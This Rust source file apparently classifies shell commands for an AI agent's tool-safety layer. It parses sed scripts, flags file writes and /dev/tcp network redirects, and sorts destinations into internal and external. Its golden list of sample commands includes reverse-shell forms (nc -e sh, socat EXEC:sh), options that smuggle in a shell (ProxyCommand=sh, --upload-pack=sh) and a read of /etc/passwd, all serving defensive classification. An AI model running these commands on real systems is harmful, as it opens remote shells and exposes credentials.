/// (`[:...:]`, `[=..=]`, `[. .. .]`). Returns `false` if the bracket is unclosed.
fn skip_posix_bracket(chars: &mut std::iter::Peekable<std::str::Chars<'_>>) -> bool {
    if chars.peek() == Some(&'^') {
        chars.next();
    }
    // A `]` immediately after `[` or `[^` is a literal character, not the closing bracket.
    if chars.peek() == Some(&']') {
        chars.next();
    }
    while let Some(c) = chars.next() {
        if c == ']' {
            return true;
        }
        if c == '[' && matches!(chars.peek(), Some(':' | '=' | '.')) {
            let class_delim = chars.next().expect("peeked");
            let mut closed = false;
            while let Some(cc) = chars.next() {
                if cc == class_delim && chars.peek() == Some(&']') {
                    chars.next();
                    closed = true;
                    break;
                }
            }
            if !closed {
                return false;
            }
        }
    }
    false
}

/// Whether a `sed` script writes a file, or `None` when it can run a shell
/// or holds a command this reader does not know.
fn sed_script(script: &str) -> Option<bool> {
    let mut writes = false;
    let mut chars = script.chars().peekable();
    let skip_line = |chars: &mut std::iter::Peekable<std::str::Chars<'_>>| {
        for c in chars.by_ref() {
            if c == '\n' {
                break;
            }
        }
    };
    // Skip to the unescaped `delim`. When `is_regex` is true, delimiters inside
    // POSIX `[...]` bracket expressions do not terminate the regex.
    let delimited =
        |chars: &mut std::iter::Peekable<std::str::Chars<'_>>, delim: char, is_regex: bool| {
            while let Some(c) = chars.next() {
                if c == '\\' {
                    chars.next();
                } else if is_regex && c == '[' && delim != '[' {
                    if !skip_posix_bracket(chars) {
                        return false;
                    }
                } else if c == delim {
                    return true;
                }
            }
            false
        };
    while let Some(c) = chars.next() {
        match c {
            c if c.is_whitespace() || c.is_ascii_digit() => {}
            ';' | ',' | '$' | '!' | '{' | '}' | '~' | '+' | '=' => {}
            '/' => {
                if !delimited(&mut chars, '/', true) {
                    return None;
                }
            }
            '\\' => {
                let delim = chars.next()?;
                if !delimited(&mut chars, delim, true) {
                    return None;
                }
            }
            'e' => return None,
            'w' | 'W' => {
                writes = true;
                skip_line(&mut chars);
            }
            'r' | 'R' | 'a' | 'i' | 'c' => skip_line(&mut chars),
            ':' | 'b' | 't' | 'T' => {
                for c in chars.by_ref() {
                    if matches!(c, ';' | '\n' | '}') {
                        break;
                    }
                }
            }
            's' | 'y' => {
                let delim = chars.next()?;
                let pattern_is_regex = c == 's';
                if !delimited(&mut chars, delim, pattern_is_regex)
                    || !delimited(&mut chars, delim, false)
                {
                    return None;
                }
                if c == 's' {
                    while let Some(&flag) = chars.peek() {
                        match flag {
                            'e' => return None,
                            'w' => {
                                writes = true;
                                skip_line(&mut chars);
                                break;
                            }
                            'g' | 'p' | 'i' | 'I' | 'm' | 'M' => {
                                chars.next();
                            }
                            f if f.is_ascii_digit() => {
                                chars.next();
                            }
                            _ => break,
                        }
                    }
                }
            }
            'p' | 'P' | 'd' | 'D' | 'q' | 'Q' | 'n' | 'N' | 'g' | 'G' | 'h' | 'H' | 'x' | 'l'
            | 'z' | 'F' => {}
            _ => return None,
        }
    }
    Some(writes)
}

fn is_assignment(word: &str) -> bool {
    word.split_once('=').is_some_and(|(lhs, _)| {
        let name = lhs.strip_suffix('+').unwrap_or(lhs);
        !name.is_empty() && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
    })
}

/// Whether `operator` duplicates, moves or closes a file descriptor with
/// `target` (`2>&1`, `>&2-`, `>&-`).
fn is_fd_dup(operator: &str, target: &str) -> bool {
    operator.ends_with('-')
        || (matches!(operator, ">&" | "<&")
            && (target == "-" || {
                let fd = target.strip_suffix('-').unwrap_or(target);
                !fd.is_empty() && fd.bytes().all(|b| b.is_ascii_digit())
            }))
}

/// Whether `target` is one of Bash's `/dev/tcp/...` or `/dev/udp/...`
/// pseudo-devices, which any redirection to sends or reads over the network.
fn is_bash_network_target(target: &str) -> bool {
    target.starts_with("/dev/tcp/") || target.starts_with("/dev/udp/")
}

/// Whether `redirect` writes a normal file: an output redirection (`>`,
/// `>>`, `>|`, `&>`, `&>>`, `<>`, or `>&` to a file), ignoring `/dev/null`
/// and fd dups/moves/closes (`2>&1`, `>&2-`, `2>&-`). `<>` is kept
/// defensively for pre-recorded or future parses; `tree-sitter-bash` 0.25.1
/// parses it as incomplete.
fn writes_file(redirect: &RedirectRecord) -> bool {
    let (operator, target) = (redirect.operator.as_str(), redirect.target.as_str());
    matches!(operator, ">" | ">>" | ">|" | "&>" | "&>>" | "<>" | ">&")
        && !target.is_empty()
        && target != "/dev/null"
        && !is_fd_dup(operator, target)
}

/// Shell commands whose classification is part of the tool-table digest:
/// one per argument-dependent rule in [`program_class`] and its readers,
/// which the tables alone do not describe. Add a command with each new rule.
const SHELL_GOLDEN: &[&str] = &[
    "export LANG=C",
    "export PATH=/tmp",
    "set -e",
    "fd -x rm",
    "fd pattern",
    "rg --pre cat x",
    "rg x",
    "sort --compress-program sh f",
    "sort -o out f",
    "sort f",
    "scp -o ProxyCommand=sh a b",
    "scp a b",
    "rsync -e sh a b",
    "rsync a b",
    "curl https://example.com",
    "curl -o out https://example.com",
    "curl -K cfg.txt https://example.com",
    "find . $ARGS",
    "tree -o out",
    "yq -i .a f",
    "date -s now",
    "uniq a b",
    "xxd a",
    "hostname box",
    "hostname",
    "nc host 1",
    "nc -e sh host 1",
    "ncat --sh-exec sh host 1",
    "socat TCP:host:1 EXEC:sh",
    "sed -n 1p f",
    "sed -i s/a/b/ f",
    "find . -name x",
    "find . -delete",
    "find . -exec rm {} ;",
    "git status",
    "git branch",
    "git branch -D x",
    "git tag v1",
    "git -c core.pager=sh log",
    "git push",
    "env FOO=1 ls",
    "sudo rm f",
    "ls > out",
    "ls | xargs rm",
    "sed 's/[/]/sh/e' f",
    "env",
    "echo hi > /dev/tcp/1.2.3.4/80",
    "curl -X POST https://example.com",
    "git clone --upload-pack=sh repo",
    "sort --comp=sh f",
    r"c\at /etc/passwd",
    r"echo hello\ world > out",
    "echo \"unclosed",
];

/// Whether a resolved destination is inside the deployment or outside it.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum DestinationClass {
    /// A loopback, private, link-local or unspecified address, TEST-NET-1, or
    /// a host named `localhost`, `internal` or `corp` or under an internal
    /// suffix.
    Internal,
    /// Any other host, the cloud metadata address included.
    External,
}

impl DestinationClass {
    /// The serialized name.
    #[must_use]
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::Internal => "internal",
            Self::External => "external",
        }
    }
}

/// One destination a shell command sends data to, with its class.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ShellDestination {
    pub uri: String,
    pub class: DestinationClass,
}

/// What a shell command means: the facets and effect class the tables give
/// it, why it could not be read when it could not, and where it sends data.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ShellEffectOutput {
    pub facets: FacetClassification,
    pub effect: EffectClass,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub parse_gap: Option<ParseGap>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub destinations: Vec<ShellDestination>,
    pub table_version: u32,
}

/// The meaning of the command Shell recorded as `record`. Facets and the
/// effect class come from the tables over the commands the parse recorded
/// ([`classify_record`]), and fail closed: a command any part of which the
/// tables cannot read, or whose recorded parse is incomplete (`!record.ok`,
/// which includes [`ShellRecord::default`] for a command Shell did not
/// parse), is [`FacetClassification::Unknown`] with its [`ParseGap`] and
/// names no destination. Destinations come from the record, only when its
/// parse resolved one that receives data. The command is never parsed again.
#[must_use]
pub fn shell_effect(record: &ShellRecord) -> ShellEffectOutput {
    let (facets, effect, parse_gap) = match classify_record(record) {
        Ok((facets, effect)) => (
            FacetClassification::Classified {
                facets,
                table_version: TOOL_TABLE_VERSION,
            },
            effect,
            None,
        ),
        Err(gap) => (
            FacetClassification::Unknown {
                table_version: TOOL_TABLE_VERSION,
            },
            EffectClass::Unknown,
            Some(gap),
        ),
    };
    let destination = &record.destination;
    let destinations = if record.ok
        && destination.ok
        && destination.data_outbound
        && !destination.uri.is_empty()
    {
        vec![ShellDestination {
            uri: destination.uri.clone(),
            class: destination_class(&destination.uri),
        }]
    } else {
        Vec::new()
    };
    ShellEffectOutput {
        facets,
        effect,
        parse_gap,
        destinations,
        table_version: TOOL_TABLE_VERSION,
    }
}

/// [`shell_effect`] for a command with no recorded parse: it is parsed here
/// first. For a command that exists only in memory, such as a mutant.
#[must_use]
pub fn shell_effect_of_command(command: &str) -> ShellEffectOutput {
    shell_effect(&record_shell_command(command))
}

/// The class of a URL, `host[:port]`, SCP remote `user@host:path` or email
/// address. Only the authority's host decides: userinfo, port, path, query and
/// fragment never do, and address ranges match parsed IP addresses only. The
/// cloud instance metadata address (`169.254.169.254`) is external, and so is
/// every object-storage URI (`object+s3://`, `object+gs://`,
/// `object+rclone://`), whose authority is a bucket or a remote. An authority
/// that does not parse (trailing text after a bracketed address) is external.
#[must_use]
pub fn destination_class(destination: &str) -> DestinationClass {
    if is_object_storage(destination) || !is_internal_host(destination) {
        DestinationClass::External
    } else {
        DestinationClass::Internal
    }
}

/// An object-storage URI (`object+s3://bucket/...`, `object+gs://...`,
/// `object+rclone://remote/...`). Its authority names a bucket or a remote,
/// never a network host, and the object store is outside the deployment.
fn is_object_storage(destination: &str) -> bool {
    destination
        .trim()
        .get(..7)
        .is_some_and(|scheme| scheme.eq_ignore_ascii_case("object+"))
}

const INTERNAL_HOST_NAMES: &[&str] = &["localhost", "internal", "corp"];
const INTERNAL_HOST_SUFFIXES: &[&str] = &[".internal", ".local", ".corp", ".lan", ".intranet"];

fn is_internal_ipv4(v4: Ipv4Addr) -> bool {
    // Cloud instance metadata service (IMDS) is link-local by CIDR
    // (169.254.0.0/16) but is a sensitive credential target, never a benign
    // internal host.
    if v4.octets() == [169, 254, 169, 254] {
        return false;
    }
    // RFC 5737 TEST-NET-1 (192.0.2.0/24) is non-routable and used by local
    // benchmark sandboxes for internal services.
    let octets = v4.octets();
    let is_test_net_1 = octets[0] == 192 && octets[1] == 0 && octets[2] == 2;
    v4.is_private()
        || v4.is_loopback()
        || v4.is_unspecified()
        || v4.is_link_local()
        || is_test_net_1
}

fn is_internal_ipv6(v6: Ipv6Addr) -> bool {
    if let Some(v4) = v6.to_ipv4_mapped() {
        return is_internal_ipv4(v4);
    }
    let first = v6.segments()[0];
    let is_ula = (first & 0xfe00) == 0xfc00;
    let is_link_local = (first & 0xffc0) == 0xfe80;
    v6.is_loopback() || v6.is_unspecified() || is_ula || is_link_local
}

fn is_internal_host(destination: &str) -> bool {
    let trimmed = destination.trim().to_ascii_lowercase();
    let host = destination_host(&trimmed);
    if let Ok(ip) = host.parse::<IpAddr>() {
        return match ip {
            IpAddr::V4(v4) => is_internal_ipv4(v4),
            IpAddr::V6(v6) => is_internal_ipv6(v6),
        };
    }
    let is_dns_name = !host.is_empty()
        && host
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.'));
    is_dns_name
        && (INTERNAL_HOST_NAMES.contains(&host)
            || INTERNAL_HOST_SUFFIXES.iter().any(|suf| host.ends_with(suf)))
}

fn destination_host(lower: &str) -> &str {
    let host = extract_host(lower);
    if host.parse::<Ipv6Addr>().is_ok() || lower.contains("://") {
        return host;
    }
    host.split_once(':').map_or(host, |(name, _)| name)
}

/// The host of a URL, `host[:port]` or email address: the authority with its
/// userinfo, port and trailing root dot removed.
fn extract_host(s: &str) -> &str {
    if s.parse::<Ipv6Addr>().is_ok() {
        return s;
    }
    let without_scheme = s.split_once("://").map_or(s, |(_, rest)| rest);
    // A backslash ends the authority as `/` does: WHATWG URL parsers and curl
    // read it as a path separator.
    let authority = without_scheme
        .split(['/', '\\', '?', '#'])
        .next()
        .unwrap_or(without_scheme);
    let host_port = authority.rsplit_once('@').map_or(authority, |(_, h)| h);
    let host = if let Some(bracketed) = host_port.strip_prefix('[') {
        // Only a port may follow the bracketed address; anything else leaves
        // the authority unparsed, which reads as no internal host.
        match bracketed.split_once(']') {
            Some((address, "")) => address,
            Some((address, rest))
                if rest
                    .strip_prefix(':')
                    .is_some_and(|port| port.bytes().all(|b| b.is_ascii_digit())) =>
            {
                address
            }
            _ => host_port,
        }
    } else {
        match host_port.rsplit_once(':') {
            Some((host, port)) if port.bytes().all(|b| b.is_ascii_digit()) => host,
            _ => host_port,
        }
    };
    host.strip_suffix('.').unwrap_or(host)
}

/// Append the shell tables' share of the tool-table digest to `buf`: the
/// program and git tables, the prefix, opaque and inert-env lists, the
/// argument keys each typed operation reads, and how each [`SHELL_GOLDEN`]
/// command classifies. The tool-table digest hashes this after every
/// namespace's tables.
pub fn table_digest_input(buf: &mut Vec<u8>) {
    let push_len = |buf: &mut Vec<u8>, len: usize| {
        buf.extend_from_slice(&u32::try_from(len).unwrap_or(u32::MAX).to_be_bytes());
    };
    let push_str = |buf: &mut Vec<u8>, s: &str| {
        push_len(buf, s.len());
        buf.extend_from_slice(s.as_bytes());
    };
    let push_program = |buf: &mut Vec<u8>, p: Program| {
        push_str(buf, p.effect.as_str());
        push_len(buf, p.facets.len());
        for f in p.facets {
            push_str(buf, f.as_str());
        }
    };
    for (names, prog) in PROGRAMS.iter().chain(GIT) {
        for name in *names {
            push_str(buf, name);
        }
        push_program(buf, *prog);
    }
    for list in [
        PREFIXES,
        OPAQUE,
        INERT_ENV_VARS,
        PATH_KEYS,
        SHELL_CWD_KEYS,
        SHELL_COMMAND_KEYS,
        EDITOR_CONTENT_KEYS,
        EDITOR_OLD_KEYS,
        EDITOR_NEW_KEYS,
        FETCH_URL_KEYS,
        &[FETCH_PROMPT_KEY],
    ] {
        push_len(buf, list.len());
        for item in list {
            push_str(buf, item);
        }
    }
    for command in SHELL_GOLDEN {
        push_str(buf, command);
        match shell_class(command) {
            Some((facets, effect)) => {
                push_str(buf, effect.as_str());
                push_len(buf, facets.len());
                for facet in facets.iter() {
                    push_str(buf, facet.as_str());
                }
            }
            None => push_str(buf, "unknown"),
        }
    }
}

#[cfg(test)]
mod tests;
